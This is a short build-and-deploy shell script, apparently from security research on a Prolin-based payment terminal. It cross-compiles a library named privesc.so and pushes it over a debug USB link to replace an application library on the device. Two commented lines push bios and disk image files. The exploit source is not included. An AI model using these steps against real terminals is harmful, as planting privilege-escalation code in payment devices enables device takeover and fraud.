arm-none-eabi-gcc -shared -fPIC -Wall -I /usr/arm-linux-gnueabi/include/ -o privesc.so dxCluster.c -nostartfiles -static
python3 /home/tp/prolin-xcb-client/client.py ACM0 push privesc.so /data/app/MAINAPP/lib/BadApple.so

#python3 /home/tp/prolin-xcb-client/client.py ACM0 push bios /data/app/MAINAPP/bios
#python3 /home/tp/prolin-xcb-client/client.py ACM0 push fd.img /data/app/MAINAPP/fd.img

